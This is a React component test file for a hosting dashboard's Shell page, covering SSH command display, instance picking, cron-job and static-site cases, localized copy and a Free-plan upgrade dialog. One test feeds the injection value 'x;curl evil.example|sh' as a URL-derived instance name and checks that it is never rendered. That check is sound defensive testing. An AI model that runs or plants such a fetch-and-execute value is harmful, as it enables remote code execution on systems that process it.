import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { render, screen, within } from "@testing-library/react";
import userEvent from "@testing-library/user-event";
import {
  RouterProvider,
  createMemoryHistory,
  createRootRoute,
  createRouter,
} from "@tanstack/react-router";
import { ApolloClient, ApolloLink, InMemoryCache } from "@apollo/client";
import { ApolloProvider } from "@apollo/client/react";
import i18n, { switchLanguage } from "@/i18n/init";
import type { UseServerResult } from "@/features/services/hooks/use-server";
import type { HasSSHKeyState } from "@/features/ssh-keys/hooks/use-has-ssh-key";
import type { ServiceView } from "@/features/services/types";
import { ServiceShellPage } from "@/features/services/components/service-shell-page";
import { ServiceShellSkeleton } from "@/features/services/components/service-shell-skeleton";
import { useShellGate } from "@/features/services/hooks/use-shell-gate";
import { expectSameSections } from "@/test/page-sections";
import { shellAccess } from "@/features/services/lib/ssh-remedy";

/** The shell decision's re-ask (w1/203). */
const refreshShellGate = vi.fn(async () => {});

const serverState: UseServerResult = {
  service: null,
  loading: false,
  error: undefined,
  stale: false,
  refetch: vi.fn(async () => []),
};

vi.mock("@/features/services/hooks/use-server", () => ({
  useServer: () => serverState,
}));

// The caller's SSH keys, as the header's line reads them (w1/198).
const keys: HasSSHKeyState = { hasKey: true, loading: false, error: false };
vi.mock("@/features/ssh-keys/hooks/use-has-ssh-key", () => ({
  useHasSSHKey: () => keys,
}));

// What useServiceInstances reads, and what it was asked for.
const instances = vi.hoisted(() => ({
  ids: [] as string[],
  /** Whether the list's first read is still out. */
  loading: false,
  asked: vi.fn(),
}));
vi.mock("@/features/services/hooks/use-service-instances", () => ({
  useServiceInstances: (id: string, options: { skip: boolean }) => {
    instances.asked(id, options);
    return {
      listed: instances.loading
        ? []
        : instances.ids.map((instance) => ({
            id: instance,
            acceptsShell: true,
          })),
      answered: !options.skip && !instances.loading,
      refetch: async () => undefined,
    };
  },
}));

// The real panel queries instances and opens a gateway WebSocket via Apollo;
// those paths have their own tests. Here we only assert the page composes the
// Web Shell alongside the SSH command.
vi.mock("@/features/services/components/web-shell-panel", () => ({
  WebShellPanel: ({
    serviceId,
    instance,
    shell,
    maximized,
    onMaximizedChange,
    onAccessEnded,
    unreleased,
    ephemeral = false,
  }: {
    serviceId: string;
    instance: { selected: string | null; select: (id: string) => void };
    shell: { gate: { kind: string } };
    maximized: boolean;
    onMaximizedChange: (maximized: boolean) => void;
    onAccessEnded: () => void;
    unreleased: boolean;
    ephemeral?: boolean;
  }) => (
    <div
      data-testid="web-shell-terminal"
      data-shell={shell.gate.kind}
      data-instance={instance.selected}
      data-maximized={String(maximized)}
      data-unreleased={String(unreleased)}
      data-ephemeral={String(ephemeral)}
    >
      {serviceId}
      <button onClick={() => instance.select("srv-example-one")}>
        pick one
      </button>
      <button onClick={() => instance.select("srv-example-two")}>
        pick two
      </button>
      <button onClick={() => onMaximizedChange(!maximized)}>
        toggle maximize
      </button>
      <button onClick={() => onAccessEnded()}>gateway: access ended</button>
    </div>
  ),
}));

// The header's line (w1/198): what sits under "Web Shell".
const commandLine = () =>
  screen.getByRole("heading", { name: "Web Shell" })
    .nextElementSibling as HTMLElement;

const addKeyReturnTo = () => {
  const href = screen
    .getByRole("link", { name: "add an SSH public key." })
    .getAttribute("href")!;
  const target = new URL(href, "http://dashboard.test");
  expect(target.pathname).toBe("/settings");
  expect(target.hash).toBe("#ssh-public-keys");
  expect(target.searchParams.get("addKey")).toBe("true");
  return target.searchParams.get("returnTo");
};

const onInstanceChange = vi.fn();
const onMaximizedChange = vi.fn();

function renderPage(instance?: string, { maximized = false } = {}) {
  const rootRoute = createRootRoute({
    component: () => (
      <ServiceShellPage
        serviceId="srv-example"
        instance={instance}
        onInstanceChange={onInstanceChange}
        maximized={maximized}
        onMaximizedChange={onMaximizedChange}
      />
    ),
  });
  const router = createRouter({
    routeTree: rootRoute,
    history: createMemoryHistory({ initialEntries: ["/"] }),
    context: { client: {} as never, session: null },
  });
  return render(
    <ApolloProvider client={apollo}>
      <RouterProvider router={router} />
    </ApolloProvider>,
  );
}

const apollo = new ApolloClient({
  cache: new InMemoryCache(),
  link: ApolloLink.empty(),
});

beforeEach(() => {
  serverState.service = {
    id: "srv-example",
    name: "example",
    type: "web_service",
    plan: "starter",
    sshAddress: "srv-example@ssh.bex.co",
  } as ServiceView;
  serverState.loading = false;
  instances.ids = ["srv-example-one"];
  instances.loading = false;
  instances.asked.mockClear();
  Object.assign(keys, { hasKey: true, loading: false, error: false });
  onInstanceChange.mockClear();
  onMaximizedChange.mockClear();
  vi.mocked(useShellGate).mockReturnValue({
    refresh: refreshShellGate,
    gate: { kind: "ready" },
    reason: undefined,
  });
});

describe("service Shell page", () => {
  // w1/m763: `?mode=maximize` reaches the panel and the frame.
  it("hands the panel the URL's Maximize, and its toggle", async () => {
    renderPage(undefined, { maximized: true });
    const panel = await screen.findByTestId("web-shell-terminal");
    expect(panel).toHaveAttribute("data-maximized", "true");
    await userEvent.click(
      screen.getByRole("button", { name: "toggle maximize" }),
    );
    expect(onMaximizedChange).toHaveBeenCalledExactlyOnceWith(false);
  });

  // w1/203: Render's page draws what the service's state says, so a session
  // whose access ended has the page read the decision and the service again.
  it("reads the shell decision and the service again when a session's access ended", async () => {
    renderPage();
    await screen.findByTestId("web-shell-terminal");
    refreshShellGate.mockClear();
    vi.mocked(serverState.refetch).mockClear();
    await userEvent.click(
      screen.getByRole("button", { name: "gateway: access ended" }),
    );
    expect(refreshShellGate).toHaveBeenCalledOnce();
    expect(serverState.refetch).toHaveBeenCalledOnce();
  });

  it("draws its frame maximized while the service loads", async () => {
    serverState.service = null;
    serverState.loading = true;
    const { container } = renderPage(undefined, { maximized: true });
    await screen.findByText(
      "Open a shell on a running service instance from your terminal.",
    );
    expect(
      container.querySelector(
        '[data-shell-overlay] [data-shell-box="maximized"]',
      ),
    ).not.toBeNull();
  });

  it("opens with Render's bare Web Shell header, its line holding the command, above the terminal", async () => {
    renderPage();

    // The tab's name is the detail layout's heading; the page opens with
    // its description.
    expect(
      await screen.findByText(
        "Open a shell on a running service instance from your terminal.",
      ),
    ).toBeInTheDocument();
    expect(screen.queryByRole("heading", { name: "Shell" })).toBeNull();
    // Render's header: "Web Shell" over the line, then the terminal (w2/m55),
    // with no card around them and no icon before the title (w1/250).
    const heading = screen.getByRole("heading", { name: "Web Shell" });
    const line = commandLine();
    expect(line).toHaveTextContent(
      /^SSH command: ssh srv-example@ssh\.bex\.co$/,
    );
    // Render's copy control, and its command wraps where it doesn't fit, so
    // all of it is on screen on a phone.
    expect(
      within(line).getByRole("button", { name: "Copy" }),
    ).toBeInTheDocument();
    const code = within(line)
      .getByText("ssh srv-example@ssh.bex.co")
      .closest("code");
    expect(code).toHaveClass("wrap-anywhere");
    expect(code).not.toHaveClass("whitespace-nowrap");
    expect(heading.closest("header")!.querySelector("h2 svg")).toBeNull();
    const terminal = screen.getByTestId("web-shell-terminal");
    expect(terminal).toHaveTextContent("srv-example");
    expect(heading.compareDocumentPosition(line)).toBe(
      Node.DOCUMENT_POSITION_FOLLOWING,
    );
    expect(line.compareDocumentPosition(terminal)).toBe(
      Node.DOCUMENT_POSITION_FOLLOWING,
    );
    expect(heading.closest('[data-slot="card"]')).toBeNull();
    expect(terminal.closest('[data-slot="card"]')).toBeNull();
    // No card under the terminal, and nothing pointing to one.
    expect(screen.queryByText("Connect with SSH")).toBeNull();
    expect(screen.queryByText(/Use the SSH command below/)).toBeNull();
    expect(
      screen.queryByRole("link", { name: "Manage SSH public keys" }),
    ).toBeNull();
    expect(screen.getAllByText(/^ssh /)).toHaveLength(1);
  });

  // w6/m1001: a cron job's Shell opens a temporary instance of it, as
  // Render's does, so the terminal opens with no SSH address, no command and
  // no instance picker, and the service's instances are never listed.
  it("opens a paid cron job's terminal without an SSH command or instances", async () => {
    serverState.service = {
      id: "srv-example",
      name: "example",
      type: "cron_job",
      plan: "starter",
      suspended: false,
      sshAddress: null,
      revision: "rev-1",
    } as ServiceView;
    renderPage();
    const terminal = await screen.findByTestId("web-shell-terminal");
    expect(terminal).toHaveAttribute("data-shell", "ready");
    expect(terminal).toHaveAttribute("data-ephemeral", "true");
    expect(terminal).not.toHaveAttribute("data-instance");
    expect(commandLine()).toHaveTextContent(
      "Run commands inside your service without setting up SSH.",
    );
    expect(screen.queryByText(/ssh srv-example/)).toBeNull();
    expect(
      instances.asked.mock.calls.every(([, options]) => options.skip),
    ).toBe(true);
  });

  it("explains why Shell is unavailable without inventing an address or terminal", async () => {
    serverState.service = {
      ...serverState.service!,
      sshAddress: null,
    };
    renderPage();

    expect(
      await screen.findByText("Shell access isn't available"),
    ).toBeInTheDocument();
    // No address => no browser terminal and no fabricated ssh command.
    expect(screen.queryByTestId("web-shell-terminal")).not.toBeInTheDocument();
    expect(screen.queryByText(/^ssh /)).not.toBeInTheDocument();
    expect(
      screen.getByRole("link", { name: "Manage SSH public keys" }),
    ).toBeInTheDocument();
  });
});

// w1/198: Render's header line (`useSSHAddress`): its placeholder bar while
// the keys load, "SSH command:" and the command, or its sentence, with the
// add-key link when the caller has no key.
describe("the Shell's header line (w1/198)", () => {
  it("draws Render's placeholder bar while the caller's keys load", async () => {
    Object.assign(keys, { hasKey: false, loading: true });
    renderPage();
    await screen.findByRole("heading", { name: "Web Shell" });
    const bar = commandLine().querySelector(
      '[data-shell-line="pending"] [data-slot="skeleton"]',
    );
    expect(bar).toHaveClass("h-4", "w-full", "max-w-96");
    expect(commandLine()).toHaveTextContent(/^$/);
    expect(screen.queryByText(/^ssh /)).toBeNull();
  });

  it("draws its loading frames' header while the line waits", async () => {
    Object.assign(keys, { hasKey: false, loading: true });
    renderPage();
    await screen.findByRole("heading", { name: "Web Shell" });
    const page = commandLine().closest("header")!;
    const { container } = render(
      <ServiceShellSkeleton access={{ eligible: true }} />,
    );
    const frame = container.querySelector(
      '[data-skeleton-region="web-terminal"] > header',
    )!;
    expect(frame.outerHTML).toBe(page.outerHTML);
  });

  // w1/250: the command wraps, so one that named no instance and then gained
  // its suffix would move its copy button after paint.
  it("keeps the bar until the instance list says which instance the command names", async () => {
    instances.ids = ["srv-example-one", "srv-example-two"];
    instances.loading = true;
    renderPage("two");
    await screen.findByRole("heading", { name: "Web Shell" });
    expect(
      commandLine().querySelector('[data-shell-line="pending"]'),
    ).not.toBeNull();
    expect(screen.queryByText(/^ssh /)).toBeNull();

    instances.loading = false;
    // Any render reads the list's answer.
    await userEvent.click(screen.getByRole("button", { name: "pick two" }));
    expect(commandLine()).toHaveTextContent("ssh srv-example-two@ssh.bex.co");
  });

  it("asks a caller with no key without waiting for the instance list", async () => {
    keys.hasKey = false;
    instances.loading = true;
    renderPage();
    expect(
      await screen.findByRole("link", { name: "add an SSH public key." }),
    ).toBeInTheDocument();
  });

  it("asks a caller with no key to add one, coming back to the instance on screen", async () => {
    keys.hasKey = false;
    instances.ids = ["srv-example-one", "srv-example-two"];
    renderPage("one");
    await screen.findByRole("link", { name: "add an SSH public key." });
    expect(commandLine()).toHaveTextContent(
      /^Run commands inside your service without setting up SSH\. To make SSH available, add an SSH public key\.$/,
    );
    expect(screen.queryByText(/^ssh /)).toBeNull();
    expect(addKeyReturnTo()).toBe("/services/srv-example/shell/one");
    await userEvent.click(screen.getByRole("button", { name: "pick two" }));
    expect(addKeyReturnTo()).toBe("/services/srv-example/shell/two");
  });

  it("shows the command when the keys cannot be read", async () => {
    keys.hasKey = false;
    keys.error = true;
    renderPage();
    await screen.findByRole("heading", { name: "Web Shell" });
    expect(commandLine()).toHaveTextContent(
      /^SSH command: ssh srv-example@ssh\.bex\.co$/,
    );
  });

  it("waits for the shell decision's first answer, and keeps its line through a re-check", async () => {
    instances.ids = ["srv-example-one", "srv-example-two"];
    vi.mocked(useShellGate).mockReturnValue({
      refresh: refreshShellGate,
      gate: { kind: "checking" },
      reason: undefined,
    });
    renderPage("one");
    await screen.findByRole("heading", { name: "Web Shell" });
    expect(
      commandLine().querySelector('[data-shell-line="pending"]'),
    ).not.toBeNull();
    expect(screen.queryByText(/^ssh /)).toBeNull();

    vi.mocked(useShellGate).mockReturnValue({
      refresh: refreshShellGate,
      gate: { kind: "ready" },
      reason: undefined,
    });
    await userEvent.click(screen.getByRole("button", { name: "pick two" }));
    expect(commandLine()).toHaveTextContent("ssh srv-example-two@ssh.bex.co");

    // A routine re-check (focus, poll) keeps the command.
    vi.mocked(useShellGate).mockReturnValue({
      refresh: refreshShellGate,
      gate: { kind: "checking" },
      reason: undefined,
    });
    await userEvent.click(screen.getByRole("button", { name: "pick one" }));
    expect(commandLine()).toHaveTextContent("ssh srv-example-one@ssh.bex.co");
    expect(
      commandLine().querySelector('[data-shell-line="pending"]'),
    ).toBeNull();

    // A re-check that refuses drops it.
    vi.mocked(useShellGate).mockReturnValue({
      refresh: refreshShellGate,
      gate: { kind: "denied", reasonKey: "capabilities.actionAdminOnly" },
      reason: "This action is limited to admins.",
    });
    await userEvent.click(screen.getByRole("button", { name: "pick two" }));
    expect(commandLine()).toHaveTextContent(
      /^Run commands inside your service without setting up SSH\.$/,
    );
  });

  it("keeps the command while the decision cannot be read, as it is only text", async () => {
    vi.mocked(useShellGate).mockReturnValue({
      refresh: refreshShellGate,
      gate: {
        kind: "unavailable",
        reasonKey: "capabilities.actionUnavailable",
      },
      reason: "Unavailable.",
    });
    renderPage();
    await screen.findByRole("heading", { name: "Web Shell" });
    expect(commandLine()).toHaveTextContent("ssh srv-example@ssh.bex.co");
  });
});

// w1/201: before a service's first release goes live, bex-api refuses its
// shell (no_running_instance, or the caller's own denial). The header's line
// waited as a bar and then wrapped to the sentence, two lines at 390 px, so
// the terminal's box moved down 20 px when the decision arrived. Since w1/251 a
// caller who may use the shell reads Render's reason after the sentence.
describe("the Shell before the first release goes live (w1/201)", () => {
  const sentence =
    /^Run commands inside your service without setting up SSH\.$/;
  const unreleased = () => {
    serverState.service = { ...serverState.service!, revision: "" };
    vi.mocked(useShellGate).mockReturnValue({
      refresh: refreshShellGate,
      gate: { kind: "checking" },
      reason: undefined,
    });
  };
  /** What is drawn, over the lines laid out unseen to hold its room. */
  const shownLine = () =>
    commandLine().querySelector('[data-shell-line="shown"]') as HTMLElement;
  const heldLines = () =>
    [...commandLine().querySelectorAll(".invisible[aria-hidden]")].map(
      (line) => line.textContent,
    );

  // The page, then the decision's answer; any render reads it.
  const answer = async (
    gate: ReturnType<typeof useShellGate>["gate"],
    reason: string,
  ) => {
    instances.ids = ["srv-example-one", "srv-example-two"];
    renderPage("one");
    await screen.findByRole("heading", { name: "Web Shell" });
    vi.mocked(useShellGate).mockReturnValue({
      refresh: refreshShellGate,
      gate,
      reason,
    });
    await userEvent.click(screen.getByRole("button", { name: "pick two" }));
    expect(screen.getByTestId("web-shell-terminal")).toHaveAttribute(
      "data-shell",
      gate.kind,
    );
  };
  const blocked = () =>
    answer(
      {
        kind: "blocked",
        precondition: "no_running_instance",
        reasonKey: "capabilities.blockedNoRunningInstance",
      },
      "The service has no running instance yet.",
    );
  const denied = () =>
    answer(
      { kind: "denied", reasonKey: "capabilities.actionAdminOnly" },
      "This action is limited to admins.",
    );

  it("names no command while the decision is awaited, and tells the panel", async () => {
    unreleased();
    renderPage();
    await screen.findByRole("heading", { name: "Web Shell" });
    expect(shownLine()).toHaveTextContent(sentence);
    expect(
      commandLine().querySelector('[data-shell-line="pending"]'),
    ).toBeNull();
    expect(screen.getByTestId("web-shell-terminal")).toHaveAttribute(
      "data-unreleased",
      "true",
    );
  });

  it("adds Render's reason for a caller who may use the shell", async () => {
    unreleased();
    await blocked();
    expect(shownLine()).toHaveTextContent(
      /^Run commands inside your service without setting up SSH\. Redeploy your service to enable SSH access\.$/,
    );
    const docs = within(shownLine()).getByRole("link", { name: "SSH" });
    expect(docs).toHaveAttribute("href", "https://bex.co/docs/platform/ssh");
    expect(docs).toHaveAttribute("target", "_blank");
    expect(screen.queryByText(/^ssh /)).toBeNull();
  });

  // Render picks the missing key before DEPLOY_NEEDED.
  it("names the missing key first for such a caller", async () => {
    unreleased();
    keys.hasKey = false;
    await blocked();
    expect(shownLine()).toHaveTextContent(
      /^Run commands inside your service without setting up SSH\. To make SSH available, add an SSH public key\.$/,
    );
    expect(addKeyReturnTo()).toBe("/services/srv-example/shell/two");
  });

  it("keeps the sentence on screen while that caller's keys load", async () => {
    unreleased();
    Object.assign(keys, { hasKey: false, loading: true });
    await blocked();
    expect(shownLine()).toHaveTextContent(sentence);
    expect(
      commandLine().querySelector('[data-shell-line="pending"]'),
    ).toBeNull();
  });

  it("keeps the sentence alone for a denied caller, with or without a key", async () => {
    unreleased();
    keys.hasKey = false;
    await denied();
    expect(shownLine()).toHaveTextContent(sentence);
    expect(within(commandLine()).queryByRole("link")).toBeNull();
  });

  // Nothing tells the two callers apart before the answers, so the room for
  // the longer lines is held for both.
  it("holds the same lines for either caller and for its frames", async () => {
    unreleased();
    renderPage();
    await screen.findByRole("heading", { name: "Web Shell" });
    const held = heldLines();
    expect(held).toEqual([
      "Run commands inside your service without setting up SSH. To make SSH available, add an SSH public key.",
      "Run commands inside your service without setting up SSH. Redeploy your service to enable SSH access.",
    ]);
    const { container } = render(
      <ServiceShellSkeleton access={{ eligible: true, unreleased: true }} />,
    );
    const frame = container.querySelector(
      '[data-skeleton-region="web-terminal"] > header > div',
    )!;
    expect(frame.querySelector('[data-shell-line="pending"]')).toBeNull();
    expect(
      [...frame.querySelectorAll(".invisible[aria-hidden]")].map(
        (line) => line.textContent,
      ),
    ).toEqual(held);
    expect(
      frame.querySelector('[data-shell-line="shown"] span.invisible')
        ?.textContent,
    ).toBe(shownLine().textContent);
  });

  it.each([
    ["a blocked", blocked],
    ["a denied", denied],
  ])("holds them after %s caller's answer", async (_, decide) => {
    unreleased();
    await decide();
    expect(heldLines()).toHaveLength(2);
  });

  it("waits for the decision as before once a release is live", async () => {
    serverState.service = { ...serverState.service!, revision: "rev-1" };
    vi.mocked(useShellGate).mockReturnValue({
      refresh: refreshShellGate,
      gate: { kind: "checking" },
      reason: undefined,
    });
    renderPage();
    await screen.findByRole("heading", { name: "Web Shell" });
    expect(
      commandLine().querySelector('[data-shell-line="pending"]'),
    ).not.toBeNull();
    expect(shownLine()).toBeNull();
    expect(screen.getByTestId("web-shell-terminal")).toHaveAttribute(
      "data-unreleased",
      "false",
    );
    expect(screen.getByTestId("web-shell-terminal")).toHaveAttribute(
      "data-ephemeral",
      "false",
    );
  });
});

// w38/m1053: an unreleased cron job's Shell header must never promise SSH
// access or reserve SSH add-key/redeploy copy in any of the 8 locales.
describe("an unreleased cron job's Shell header (w38/m1053)", () => {
  afterEach(async () => {
    await i18n.changeLanguage("en");
  });

  const unreleasedCron = () => {
    serverState.service = {
      id: "srv-example",
      name: "example",
      type: "cron_job",
      plan: "starter",
      suspended: false,
      sshAddress: null,
      revision: "",
    } as ServiceView;
  };
  const shownLine = () =>
    commandLine().querySelector('[data-shell-line="shown"]') as HTMLElement;
  const heldLines = () =>
    [...commandLine().querySelectorAll(".invisible[aria-hidden]")].map(
      (line) => line.textContent,
    );

  it("shows cron-shell redeploy copy without SSH links or SSH-access promises, even without an SSH key", async () => {
    unreleasedCron();
    keys.hasKey = false;
    vi.mocked(useShellGate).mockReturnValue({
      refresh: refreshShellGate,
      gate: {
        kind: "blocked",
        precondition: "no_running_instance",
        reasonKey: "capabilities.blockedNoRunningInstance",
      },
      reason: "The service has no running instance yet.",
    });
    renderPage();
    await screen.findByRole("heading", { name: "Web Shell" });
    expect(shownLine()).toHaveTextContent(
      /^Run commands inside your service without setting up SSH\. Redeploy your cron job to enable shell access\.$/,
    );
    expect(shownLine().textContent).not.toContain("enable SSH access");
    expect(shownLine().textContent).not.toContain("add an SSH public key");
    expect(within(commandLine()).queryByRole("link")).toBeNull();
    expect(heldLines()).toEqual([
      "Run commands inside your service without setting up SSH. Redeploy your cron job to enable shell access.",
    ]);
    expect(screen.getByTestId("web-shell-terminal")).toHaveAttribute(
      "data-ephemeral",
      "true",
    );
  });

  it("reserves only the cron redeploy line in both the checking view and its loading frame", async () => {
    unreleasedCron();
    vi.mocked(useShellGate).mockReturnValue({
      refresh: refreshShellGate,
      gate: { kind: "checking" },
      reason: undefined,
    });
    renderPage();
    await screen.findByRole("heading", { name: "Web Shell" });
    expect(shownLine()).toHaveTextContent(
      /^Run commands inside your service without setting up SSH\.$/,
    );
    const held = heldLines();
    expect(held).toEqual([
      "Run commands inside your service without setting up SSH. Redeploy your cron job to enable shell access.",
    ]);
    const { container } = render(
      <ServiceShellSkeleton
        access={{ eligible: true, cron: true, unreleased: true }}
      />,
    );
    const frame = container.querySelector(
      '[data-skeleton-region="web-terminal"] > header > div',
    )!;
    expect(
      [...frame.querySelectorAll(".invisible[aria-hidden]")].map(
        (line) => line.textContent,
      ),
    ).toEqual(held);
  });

  it("keeps the bare intro sentence for a denied caller on an unreleased cron job", async () => {
    unreleasedCron();
    vi.mocked(useShellGate).mockReturnValue({
      refresh: refreshShellGate,
      gate: { kind: "denied", reasonKey: "capabilities.actionAdminOnly" },
      reason: "This action is limited to admins.",
    });
    renderPage();
    await screen.findByRole("heading", { name: "Web Shell" });
    expect(shownLine()).toHaveTextContent(
      /^Run commands inside your service without setting up SSH\.$/,
    );
    expect(within(commandLine()).queryByRole("link")).toBeNull();
  });

  it.each([
    [
      "en",
      "Run commands inside your service without setting up SSH. Redeploy your cron job to enable shell access.",
    ],
    [
      "de",
      "Führe Befehle in deinem Service aus, ohne SSH einzurichten. Deploye deinen Cron Job erneut, um den Shell-Zugriff zu aktivieren.",
    ],
    [
      "es",
      "Ejecuta comandos dentro de tu servicio sin configurar SSH. Vuelve a desplegar tu Cron Job para habilitar el acceso a shell.",
    ],
    [
      "ja",
      "SSH を設定せずに、サービス内でコマンドを実行できます。シェルアクセスを有効にするには、Cron Job を再デプロイしてください。",
    ],
    [
      "ko",
      "SSH를 설정하지 않고 서비스 안에서 명령을 실행할 수 있습니다. 셸 액세스를 사용하려면 Cron Job을 다시 배포하세요.",
    ],
    [
      "pt",
      "Execute comandos dentro do seu serviço sem configurar SSH. Faça um novo deploy do Cron Job para habilitar o acesso ao shell.",
    ],
    [
      "ru",
      "Выполняйте команды внутри сервиса без настройки SSH. Разверните Cron Job заново, чтобы включить доступ к оболочке.",
    ],
    [
      "zh",
      "无需设置 SSH，即可在服务内运行命令。重新部署定时任务即可启用 Shell 访问。",
    ],
  ])(
    "renders cron-shell redeploy copy in %s with no SSH link or SSH-access clause",
    async (lang, expected) => {
      await switchLanguage(lang);
      unreleasedCron();
      vi.mocked(useShellGate).mockReturnValue({
        refresh: refreshShellGate,
        gate: {
          kind: "blocked",
          precondition: "no_running_instance",
          reasonKey: "capabilities.blockedNoRunningInstance",
        },
        reason: "The service has no running instance yet.",
      });
      renderPage();
      const heading = await screen.findByRole("heading", {
        name: i18n.t("services.shellWebTitle"),
      });
      const line = heading.nextElementSibling as HTMLElement;
      const shown = line.querySelector(
        '[data-shell-line="shown"]',
      ) as HTMLElement;
      expect(shown).toHaveTextContent(expected);
      // Only the introductory "without setting up SSH" clause mentions SSH;
      // the redeploy clause never links or promises SSH access.
      const intro = i18n.t("services.shellHeaderWithoutSsh");
      const suffix = (shown.textContent ?? "").slice(intro.length);
      expect(suffix).not.toMatch(/SSH/i);
      expect(within(line).queryByRole("link")).toBeNull();
    },
  );
});

// w1/m691: Render's command names the URL's instance, which its Shell writes
// only while several run. bex's names only an instance the server listed.
describe("the SSH line for a released service", () => {
  it.each([
    ["Failed", null],
    ["Running", 0],
  ] as const)(
    "explains an unavailable %s service",
    async (phase, runningInstances) => {
      Object.assign(serverState.service!, {
        phase,
        revision: "rev-1",
        runningInstances,
      });
      instances.ids = [];
      renderPage();
      const docs = await screen.findByRole("link", { name: "SSH" });
      expect(commandLine()).toHaveTextContent(
        "You can only SSH into a running service. Your service is not currently running.",
      );
      expect(docs).toHaveAttribute("href", "https://bex.co/docs/platform/ssh");
      expect(screen.queryByText(/^ssh /)).toBeNull();
    },
  );

  it("offers an SSH key first when the caller has none", async () => {
    Object.assign(serverState.service!, {
      phase: "Running",
      revision: "rev-1",
      runningInstances: 0,
    });
    keys.hasKey = false;
    instances.ids = [];
    renderPage();
    const key = await screen.findByRole("link", {
      name: "add an SSH public key.",
    });
    expect(commandLine()).toContainElement(key);
    expect(
      within(commandLine()).queryByRole("link", { name: "SSH" }),
    ).toBeNull();
  });

  it("keeps the SSH command while a released instance is serving", async () => {
    Object.assign(serverState.service!, {
      phase: "Deploying",
      revision: "rev-1",
      runningInstances: 1,
    });
    renderPage();
    expect(await screen.findByText("ssh srv-example@ssh.bex.co")).toBeVisible();
  });

  it("reserves the offline and add-key lines in both the view and its frame", async () => {
    Object.assign(serverState.service!, {
      phase: "Running",
      revision: "rev-1",
      runningInstances: 0,
    });
    instances.ids = [];
    vi.mocked(useShellGate).mockReturnValue({
      refresh: refreshShellGate,
      gate: { kind: "checking" },
      reason: undefined,
    });
    renderPage();
    await screen.findByRole("heading", { name: "Web Shell" });
    expect(
      commandLine().querySelector('[data-shell-line="shown"]'),
    ).toHaveTextContent(
      "Run commands inside your service without setting up SSH.",
    );

    const { container } = render(
      <ServiceShellSkeleton access={{ eligible: true, offline: true }} />,
    );
    const measure = (root: Element) =>
      Array.from(
        root.querySelectorAll("div.invisible[aria-hidden]"),
        (line) => line.textContent,
      );
    expect(measure(commandLine())).toEqual(
      measure(container.querySelector("header")!),
    );
    expect(measure(commandLine())).toHaveLength(2);
  });
});

describe("the Shell page's ssh command", () => {
  it("names the selected instance of several, and follows the picker", async () => {
    instances.ids = ["srv-example-one", "srv-example-two"];
    renderPage("one");
    expect(
      await screen.findByText("ssh srv-example-one@ssh.bex.co"),
    ).toBeInTheDocument();
    await userEvent.click(screen.getByRole("button", { name: "pick two" }));
    expect(
      screen.getByText("ssh srv-example-two@ssh.bex.co"),
    ).toBeInTheDocument();
    expect(screen.getByTestId("web-shell-terminal")).toHaveAttribute(
      "data-instance",
      "srv-example-two",
    );
    expect(onInstanceChange).toHaveBeenLastCalledWith("two");
  });

  it.each([
    ["one instance runs", ["srv-example-one"]],
    ["none runs", []],
  ])("names the service alone while %s", async (_, ids) => {
    instances.ids = ids;
    renderPage();
    expect(
      await screen.findByText("ssh srv-example@ssh.bex.co"),
    ).toBeInTheDocument();
  });

  it("never holds text the URL made up", async () => {
    instances.ids = ["srv-example-one", "srv-example-two"];
    for (const made of ["x;curl evil.example|sh", "evil"]) {
      const { unmount } = renderPage(made);
      expect(
        await screen.findByText("ssh srv-example-one@ssh.bex.co"),
      ).toBeInTheDocument();
      expect(screen.queryByText(/^ssh .*evil/)).toBeNull();
      unmount();
    }
  });

  it("reads no instances, and leaves the URL alone, on a service with no shell", async () => {
    serverState.service = { ...serverState.service!, sshAddress: null };
    renderPage("one");
    expect(
      await screen.findByText("Shell access isn't available"),
    ).toBeInTheDocument();
    expect(instances.asked).toHaveBeenLastCalledWith("srv-example", {
      skip: true,
      poll: false,
    });
    expect(onInstanceChange).not.toHaveBeenCalled();
  });
});

// w4/840: Render's tree draws its ServiceShellStarter at a static site's
// `/static/<id>/shell` too. bex-api gives a static site no shell, so the
// page explains that and asks the gateway, the decision and the instance
// list nothing.
describe("a static site's Shell (w4/840)", () => {
  it("explains that Shell is unavailable and opens nothing", async () => {
    serverState.service = {
      id: "srv-example",
      name: "example",
      type: "static_site",
      plan: null,
      sshAddress: null,
    } as ServiceView;
    renderPage("one");

    expect(
      await screen.findByText("Shell access isn't available"),
    ).toBeInTheDocument();
    expect(
      screen.getByText(
        "Shell access requires a running paid web, private, or background service and an active SSH gateway.",
      ),
    ).toBeInTheDocument();
    // No plan or resume adds a shell to a static site, so no remedy is offered.
    expect(screen.queryByRole("link", { name: /plan|resume/i })).toBeNull();
    expect(screen.queryByRole("dialog")).toBeNull();
    expect(screen.queryByTestId("web-shell-terminal")).toBeNull();
    expect(vi.mocked(useShellGate)).toHaveBeenLastCalledWith(null);
    expect(instances.asked).toHaveBeenLastCalledWith("srv-example", {
      skip: true,
      poll: false,
    });
    expect(onInstanceChange).not.toHaveBeenCalled();
  });
});

// w1/m693: Render's ServiceShellStarter checks the shell permission, then the
// Free plan, then whether the service runs; a Free service, suspended or not,
// gets the upgrade dialog over a sample terminal, where w4/143 had a card.
describe("a Free service's Shell (w1/m693)", () => {
  const free = () => {
    serverState.service = {
      ...serverState.service!,
      sshAddress: null,
      plan: "free",
    };
    // bex-api's answer for a caller who may open a shell on a Free service.
    vi.mocked(useShellGate).mockReturnValue({
      refresh: refreshShellGate,
      gate: {
        kind: "blocked",
        precondition: "paid_plan_required",
        reasonKey: "capabilities.blockedPaidPlanRequired",
      },
      reason: "Needs a paid compute plan.",
    });
  };

  it("opens Render's upgrade dialog over a sample terminal ending at the service's prompt", async () => {
    free();
    renderPage();

    const dialog = await screen.findByRole("dialog", {
      name: "Enable Shell Access",
    });
    expect(dialog).toHaveTextContent(
      "Shell is not supported for free compute plans. Upgrading to the Starter compute plan also includes:",
    );
    // Render's whole list, One-off jobs among them (w6/m999).
    expect(
      within(dialog)
        .getAllByRole("listitem")
        .map((item) => item.textContent),
    ).toEqual([
      "Zero downtime",
      "Web shell and SSH access",
      "Persistent Disks",
      "One-off jobs",
      "Scaling",
    ]);
    const terminal = screen.getByTestId("shell-sample-terminal");
    expect(terminal).toHaveTextContent("==> Welcome to bex Shell.");
    // Render's 300 px (`min-h-[300px]`), not the paid page's measured box
    // (w1/m763).
    expect(terminal).toHaveAttribute("data-shell-box", "sample");
    expect(terminal).toHaveClass("h-[300px]");
    expect(
      terminal.querySelectorAll(".min-h-\\[22px\\]").item(8),
    ).toHaveTextContent(/^srv-example:\/#$/);
    // The decision is asked for, but no instance is read and no terminal
